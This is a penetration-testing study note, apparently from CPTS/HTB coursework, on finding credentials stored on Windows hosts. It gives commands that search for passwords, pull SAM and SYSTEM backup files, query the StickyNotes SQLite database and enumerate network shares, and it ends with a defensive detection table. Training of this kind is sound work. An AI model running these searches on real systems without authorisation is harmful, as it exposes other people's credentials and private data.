```markdown
---
tags:
  - cpts
  - penetration-testing
  - advanced-credential-hunting
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Advanced Credential Hunting

> **🎯 Objective:** Identify and extract credentials from unexpected locations in a Windows environment.

---

## 📋 Overview

Advanced file system searching reveals credentials stored in non-standard locations such as StickyNotes databases, network share drives, system backup files, and application-specific storage. This involves manual search techniques complemented by automated enumeration tools.

**Key Concepts:**
- Advanced File System Searching
- Manual Search Techniques
- Automated Enumeration Tools
- SQLite Database Analysis

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Basic string searches for password strings in files
cd c:\Users\htb-student\Documents & findstr /SI /M "password" *.xml *.ini *.txt

# PowerShell string search
select-string -Path C:\Users\htb-student\Documents\*.txt -Pattern password

# Search with case-insensitive pattern
findstr /si password *.xml *.ini *.txt *.config

# Recursive file extension search
Get-ChildItem C:\ -Recurse -Include *.rdp, *.config, *.vnc, *.cred -ErrorAction Ignore
```

### Service-Specific Enumeration
```bash
# Search for specific file extensions
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*

# Find config files system-wide
where /R C:\ *.config

# Common high-value extensions:
*.kdbx, *.vmdk, *.vdhx, *.ppk, *.rdp, *.vnc, *.cred, *.config
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `plum.sqlite` / `plum.sqlite-shm` / `plum.sqlite-wal` | StickyNotes database with plaintext credentials |
| `pagefile.sys` | Virtual memory file containing sensitive data |
| `NetSetup.log` | Network setup logs with potential passwords |
| `sam`, `system`, `software`, `security` | System registry backup files with stored credentials |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| StickyNotes database with plaintext credentials | Compromises user accounts and sensitive information | High |
| System registry backup files with stored credentials | Provides access to system-level privileges | Critical |
| Network share drives containing sensitive documents | Exposes confidential data to unauthorized users | Medium |

### Misconfiguration Checklist
- [ ] Unsecured network shares
- [ ] Inadequate file permissions on critical directories
- [ ] Lack of monitoring for SQLite database queries

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: StickyNotes Database Analysis
```bash
# PowerShell SQLite query
Set-ExecutionPolicy Bypass -Scope Process
cd .\PSSQLite\
Import-Module .\PSSQLite.psd1

$db = 'C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite'
Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note" | ft -wrap
```

### Attack Vector 2: System Backup File Analysis
```bash
# Search for system backup files
dir /S /B %WINDIR%\repair\sam == %WINDIR%\repair\system == %WINDIR%\repair\software

# Extract strings from binary files
strings.exe <binary_file> | findstr /i password
```

### Attack Vector 3: Network Share Drive Hunting
```bash
# Common network share credential hunting:
net view \\<server>
dir \\<server>\users\*
dir \\<server>\shared\*

# Tools for automated share hunting:
Snaffler.exe -s <domain-controller> -d <domain>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Query system registry backup files
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

### Persistence & Lateral Movement
```bash
# Copy SQLite files to attack box and use strings
strings plum.sqlite-wal | grep -i password
strings plum.sqlite | grep -i root

# Use DB Browser for SQLite
# Query: SELECT Text FROM Note;
```

---

## 🗺️ Exam Mental Model

```text
Advanced Credential Hunting
├── Manual File System Searches
│   ├── Basic String Searches
│   └── PowerShell Search Methods
├── StickyNotes Database Analysis
└── Network Share Drive Hunting
```

> [!SUCCESS] Advanced Credential Hunting Rule of Thumb
> Always check unexpected locations for credentials, such as StickyNotes databases and system backup files.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SQLite database queries on StickyNotes files | Monitor access to plum.sqlite files | Secure storage of SQLite databases |
| Registry searches for credential patterns | Implement file integrity monitoring | Regular cleanup of backup files |
| Network share enumeration activities | Review network share permissions | User education on secure password storage |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **StickyNotes databases** often contain plaintext credentials.
> 2. **System backup files** may contain registry copies with credentials.
> 3. **Network shares** frequently store sensitive documents.
> 4. **Manual searching** complements automated enumeration tools.
> 5. **Multiple file types** should be examined systematically.
> 6. **PowerShell provides powerful** search capabilities for credential hunting.

---

## 🔗 Related Topics

- [[manual-reconnaissance]]
- [[system-backup-analysis]]
- [[network-share-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: `ACADEMY-WINLPE-WS01`
- [ ] CTF Challenge: `StickyNotes Database Analysis`
- [ ] Reproduce exploit manually without tools
```